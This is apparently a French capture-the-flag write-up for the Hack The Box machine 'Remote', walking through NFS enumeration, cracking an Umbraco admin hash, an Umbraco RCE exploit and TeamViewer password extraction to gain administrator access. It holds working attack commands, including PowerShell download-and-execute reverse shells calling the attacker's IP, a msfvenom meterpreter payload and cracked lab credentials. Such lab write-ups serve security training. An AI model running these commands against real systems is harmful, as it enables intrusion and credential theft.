# Writeup Remote

## nmap

```shell
target_IP=10.129.230.172
nmap -sV -sC --reason -T4 "$target_IP" -oA remote
```
```shell
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-30 17:32 +0100
Nmap scan report for 10.129.230.172
Host is up, received echo-reply ttl 127 (0.023s latency).
Not shown: 992 closed tcp ports (reset)
PORT     STATE SERVICE       REASON          VERSION
21/tcp   open  ftp           syn-ack ttl 127 Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp   open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Home - Acme Widgets
111/tcp  open  rpcbind       syn-ack ttl 127 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp  open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds? syn-ack ttl 127
2049/tcp open  nlockmgr      syn-ack ttl 127 1-4 (RPC #100021)
5985/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: 59m59s
| smb2-time: 
|   date: 2026-12-30T17:33:10
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 71.05 seconds
```
```shell
nmap -sV -sC $remote_ip -p 2049

PORT     STATE SERVICE VERSION
2049/tcp open  mountd  1-3 (RPC #100005)
```

## Ftp

```shell
┌──(kali㉿kali)-[~]
└─$ lftp anonymous@"$target_IP"      
Password: 
lftp anonymous@10.129.230.172:~> ls                
lftp anonymous@10.129.230.172:/> ls
```
Rien de probant sur le FTP

## Dirbusting CMD - Gobuster

```shell
┌──(kali㉿kali)-[~]
└─$ gobuster dir --url http://10.129.230.172/ --wordlist /usr/share/wordlists/dirb/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.230.172/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
about-us             (Status: 200) [Size: 5441]
Blog                 (Status: 200) [Size: 5001]
blog                 (Status: 200) [Size: 5001]
contact              (Status: 200) [Size: 7880]
Contact              (Status: 200) [Size: 7880]
home                 (Status: 200) [Size: 6703]
Home                 (Status: 200) [Size: 6703]
install              (Status: 302) [Size: 126] [--> /umbraco/]
intranet             (Status: 200) [Size: 3323]
master               (Status: 500) [Size: 3420]
People               (Status: 200) [Size: 6739]
people               (Status: 200) [Size: 6739]
person               (Status: 200) [Size: 2741]
products             (Status: 200) [Size: 5328]
Products             (Status: 200) [Size: 5328]
product              (Status: 500) [Size: 3420]
umbraco              (Status: 200) [Size: 4040]
Progress: 4613 / 4613 (100.00%)
===============================================================
Finished
===============================================================
```
Découverte d'une page de login sur le CMS `umbraco`  
**url :** `http://10.129.230.172/umbraco/`  


## NFS Share

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ showmount -e 10.129.230.172
Export list for 10.129.230.172:
/site_backups (everyone)
```
Découverte d'un share NFS accessible par tous le monde `/site_backups`  

On monte le repertoire pour l'explorer  

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ mkdir share_nfs
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ sudo mount -t nfs 10.129.230.172:/site_backups $PWD/share_nfs
[sudo] password for kali:
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ la share_nfs 
total 123K
drwx------ 2 nobody nogroup 4.0K Feb 23  2020 .
drwxrwxr-x 3 kali   kali    4.0K Dec 30 18:06 ..
drwx------ 2 nobody nogroup   64 Feb 20  2020 App_Browsers
drwx------ 2 nobody nogroup 4.0K Feb 20  2020 App_Data
drwx------ 2 nobody nogroup 4.0K Feb 20  2020 App_Plugins
drwx------ 2 nobody nogroup   64 Feb 20  2020 aspnet_client
drwx------ 2 nobody nogroup  48K Feb 20  2020 bin
drwx------ 2 nobody nogroup 8.0K Feb 20  2020 Config
drwx------ 2 nobody nogroup   64 Feb 20  2020 css
-rwx------ 1 nobody nogroup  152 Nov  1  2018 default.aspx
-rwx------ 1 nobody nogroup   89 Nov  1  2018 Global.asax
drwx------ 2 nobody nogroup 4.0K Feb 20  2020 Media
drwx------ 2 nobody nogroup   64 Feb 20  2020 scripts
drwx------ 2 nobody nogroup 8.0K Feb 20  2020 Umbraco
drwx------ 2 nobody nogroup 4.0K Feb 20  2020 Umbraco_Client
drwx------ 2 nobody nogroup 4.0K Feb 20  2020 Views
-rwx------ 1 nobody nogroup  28K Feb 20  2020 Web.config
```

### Version de Umbraco

```shell
┌──(kali㉿kali)-[~/htb/machine/remote/share_nfs]
└─$ grep -Ri Configuration Web.config
<add key="umbracoConfigurationStatus" value="7.12.4" />
```

### Credentials Umbraco

```shell
┌──(kali㉿kali)-[~/htb/machine/remote/share_nfs]
└─$ find App* -name Umbraco.sdf
App_Data/Umbraco.sdf
```
```shell
┌──(kali㉿kali)-[~/htb/machine/remote/share_nfs]
└─$ strings App_Data/Umbraco.sdf | grep -iE 'admin|password'
Administratoradminb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}en-USf8512f97-cab1-4a4b-a49f-0a2054c47a1d
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-USfeb1a998-d3bf-406a-b30b-e269d7abdf50
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-US82756c26-4321-4d27-b429-1b5c7c4f882f
[SNIP]
```

## john on this hash

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ cat umbraco_hash.txt
b8be16afba8c314ad33d812f22a04991b90e2aaa

┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt umbraco_hash.txt
baconandcheese   (?)
```

```
admin@htb.local
baconandcheese
```

Après le login, j'ai pu confirmer la version de umbraco `7.12.4`

## searchsploit

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ searchsploit umbraco 7.12.4
------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                           |  Path
------------------------------------------------------------------------- ---------------------------------
Umbraco CMS 7.12.4 - Authenticated Remote Code Execution (RCE) (1)       | aspx/webapps/46153.py
Umbraco CMS 7.12.4 - Authenticated Remote Code Execution (RCE) (2)       | aspx/webapps/49488.py
------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Results
```

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ searchsploit -m aspx/webapps/46153.py      
  Exploit: Umbraco CMS 7.12.4 - Authenticated Remote Code Execution (RCE) (1)
      URL: https://www.exploit-db.com/exploits/46153
     Path: /usr/share/exploitdb/exploits/aspx/webapps/46153.py
    Codes: CVE-2019-25137
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/kali/htb/machine/remote/46153.py

                                                                                                                                                                                                                      
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ searchsploit -m aspx/webapps/49488.py
  Exploit: Umbraco CMS 7.12.4 - Authenticated Remote Code Execution (RCE) (2)
      URL: https://www.exploit-db.com/exploits/49488
     Path: /usr/share/exploitdb/exploits/aspx/webapps/49488.py
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable, with very long lines (723)
Copied to: /home/kali/htb/machine/remote/49488.py
```

### CVE-2019-25137

```shell
login = admin@htb.local
password = baconandcheese
host = http://10.129.230.172
```

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ python 49488.py -u admin@htb.local -p baconandcheese -i 'http://10.129.230.172' -c ipconfig

Windows IP Configuration


Ethernet adapter Ethernet0 2:

   Connection-specific DNS Suffix  . : .htb
   IPv6 Address. . . . . . . . . . . : dead:beef::88
   IPv6 Address. . . . . . . . . . . : dead:beef::356d:b86c:5a96:fbac
   Link-local IPv6 Address . . . . . : fe80::356d:b86c:5a96:fbac%12
   IPv4 Address. . . . . . . . . . . : 10.129.230.172
   Subnet Mask . . . . . . . . . . . : 255.255.0.0
   Default Gateway . . . . . . . . . : fe80::250:56ff:fe94:1ef7%12
                                       10.129.0.1

```

Je vais utiliser ce script pour faire un Reverse Shell  

## FootHold

Je récupère un mini reverse ps1  
https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#powershell  

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ wget https://gist.githubusercontent.com/staaldraad/204928a6004e89553a8d3db0ce527fd5/raw/fe5f74ecfae7ec0f2d50895ecf9ab9dafe253ad4/mini-reverse.ps1
```
J'ajoute mon ip
```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ grep socket mini-reverse.ps1 
$socket = new-object System.Net.Sockets.TcpClient('10.10.15.45', 4444);
```
Je lance un listener
```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ nc -lvnp 4444                                                        
listening on [any] 4444 ...
```
Je lance un serveur web python
```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```
Et enfin je relance le script
```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ python 49488.py -u admin@htb.local -p baconandcheese -i 'http://10.129.230.172' -c powershell.exe -a "-NoProfile -c IEX(New-Object Net.WebClient).DownloadString('http://10.10.15.45/mini-reverse.ps1')"
```

```shell
python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.230.172 - - [30/Dec/2026 19:54:18] "GET /mini-reverse.ps1 HTTP/1.1" 200 -
```

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ nc -lvnp 4444                                                        
listening on [any] 4444 ...
connect to [10.10.15.45] from (UNKNOWN) [10.129.230.172] 49725
```

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ nc -lvnp 4444                                                        
listening on [any] 4444 ...
connect to [10.10.15.45] from (UNKNOWN) [10.129.230.172] 49725
whoami
iis apppool\defaultapppool
pwd

Path                       
----                       
C:\windows\system32\inetsrv
[SNIP]

cd Desktop

dir


    Directory: C:\Users\Public\Desktop


Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-a----        2/20/2020   2:14 AM           1191 TeamViewer 7.lnk                                                      
-ar---       12/30/2026  12:29 PM             34 user.txt                                                              



type user.txt	
9139e[SNIP]063aed4b
```

## Stabilisation du shell

Modification dans `mini-reverse.ps1` de `cmd.exe` en `powershell.exe` pour éviter l'érreur `'IEX' is not recognized as an internal or external command,`
```shell
whoami
iis apppool\defaultapppool

IEX(IWR http://10.10.15.45/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell -RemoteIp 10.10.15.45 -RemotePort 3001 -Rows 15 -Cols 214
'IEX' is not recognized as an internal or external command,
operable program or batch file.
```

Utilisation de la méthode 2 de https://github.com/antonioCoco/ConPtyShell#method-2
```shell
stty size
nc -lvnp 3001
Wait For connection
ctrl+z
stty raw -echo; fg[ENTER]
```
Ce qui me donne

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ stty size
15 214

┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ nc -lvnp 3001
listening on [any] 3001 ...
^Z
zsh: suspended  nc -lvnp 3001

┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ stty raw -echo; fg
[1]  + continued  nc -lvnp 3001
```

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ wget https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ python3 -m http.server 80
```

Et enfin dans mon terminal `nc` sur le port 4444
```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.15.45] from (UNKNOWN) [10.129.9.168] 49693

IEX(IWR http://10.10.15.45/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell -RemoteIp 10.10.15.45 -RemotePort 3001 -Rows 15 -Cols 214
```

Et dans mon terminal sur le port 3001

```powershell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ stty raw -echo; fg
[1]  + continued  nc -lvnp 3001
                               connect to [10.10.15.45] from (UNKNOWN) [10.129.9.168] 49695


Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\windows\system32\inetsrv>  
```

## Listing services

`tasklist /svc`
```Powershell
PS C:\windows\system32\inetsrv> tasklist /svc
Error reading or writing history file 'Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt': Access to the path 'Microsoft\Windows\PowerShell\PSReadLine' is denied.
um
Image Name                     PID Services                                     
========================= ======== ============================================ 
System Idle Process              0 N/A                                          
System                           4 N/A                                          
Registry                        88 N/A                                          
smss.exe                       288 N/A   
[SNIP]
TeamViewer_Service.exe        2172 TeamViewer7
[SNIP]
```

## Version TeamViewer

```powershell
PS C:\windows\system32\inetsrv> (Get-Item "C:\Program Files (x86)\TeamViewer\Version7\TeamViewer.exe").VersionInfo    

ProductVersion   FileVersion      FileName
--------------   -----------      --------
7.0              7.0.43148.0      C:\Program Files (x86)\TeamViewer\Version7\TeamViewer.exe
```


## Récupération pass via TeamViewer CVE CVE-2019-18988
```shell
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.15.45
set LPORT 7777
set ExitOnSession false
exploit -j
```
```shell
msf exploit(multi/handler) > exploit -j
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.
msf exploit(multi/handler) > 
[*] Started reverse TCP handler on 10.10.15.45:7777 
[*] Sending stage (262331 bytes) to 10.129.9.168
[*] Meterpreter session 1 opened (10.10.15.45:7777 -> 10.129.9.168:49708) at 2026-12-30 21:57:25 +0100
```

```shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.45 LPORT=7777 -f psh-reflection -o m.ps1
python3 -m http.server 80
```

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.10.15.45/m.ps1')
```

```shell
┌──(kali㉿kali)-[~/htb/machine/remote]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.15.45] from (UNKNOWN) [10.129.9.168] 49713
IEX (New-Object Net.WebClient).DownloadString('http://10.10.15.45/m.ps1')
```

```shell
msf exploit(multi/handler) > sessions ls

Active sessions
===============

  Id  Name  Type                     Information                          Connection
  --  ----  ----                     -----------                          ----------
  3         meterpreter x64/windows  IIS APPPOOL\DefaultAppPool @ REMOTE  10.10.15.45:7777 -> 10.129.9.168:49715 (10.129.9.168)

msf exploit(multi/handler) > search teamviewer

Matching Modules
================

   #  Full Name                                             Disclosure Date  Rank    Check  Name
   -  ---------                                             ---------------  ----    -----  ----
   0  auxiliary/server/teamviewer_uri_smb_redirect          .                normal  No     TeamViewer Unquoted URI Handler SMB Redirect
   1  post/windows/gather/credentials/teamviewer_passwords  .                normal  No     Windows Gather TeamViewer Passwords


Interact with a module by name or index. For example info 1, use 1 or use post/windows/gather/credentials/teamviewer_passwords

msf exploit(multi/handler) > use 1
msf post(windows/gather/credentials/teamviewer_passwords) > set SESSION 3
SESSION => 3
msf post(windows/gather/credentials/teamviewer_passwords) > show options

Module options (post/windows/gather/credentials/teamviewer_passwords):

   Name          Current Setting  Required  Description
   ----          ---------------  --------  -----------
   SESSION       3                yes       The session to run this module on
   WINDOW_TITLE  TeamViewer       no        Specify a title for getting the window handle, e.g. TeamViewer


View the full module info with the info, or info -d command.

msf post(windows/gather/credentials/teamviewer_passwords) > run 
[*] Finding TeamViewer Passwords on REMOTE
[+] Found Unattended Password: !R3m0te!
[+] Passwords stored in: /home/kali/.msf4/loot/20261230220744_default_10.129.9.168_host.teamviewer__514241.txt
[*] <---------------- | Using Window Technique | ---------------->
[*] TeamViewer's language setting options are ''
[*] TeamViewer's version is ''
[-] Unable to find TeamViewer's process
[*] Post module execution completed
```

```
!R3m0te!
```

## Recherche du lastlogon
``` powershell
PS C:\windows\system32\inetsrv> Get-LocalUser | ft Name,Enabled,LastLogon
Get-LocalUser | ft Name,Enabled,LastLogon

Name               Enabled LastLogon            
----               ------- ---------            
Administrator         True 12/30/2026 3:47:45 PM
DefaultAccount       False                      
Guest                False                      
WDAGUtilityAccount   False 
```

## evil-winrm SMB Remote
```shell
┌──(kali㉿kali)-[~]
└─$ evil-winrm -i 10.129.9.168 -u administrator -p '!R3m0te!'
                                        
Evil-WinRM shell v4.1
Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> ls
*Evil-WinRM* PS C:\Users\Administrator> cd "C:/Users/Administrator/Desktop/"
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/30/2026   3:47 PM             34 root.txt
```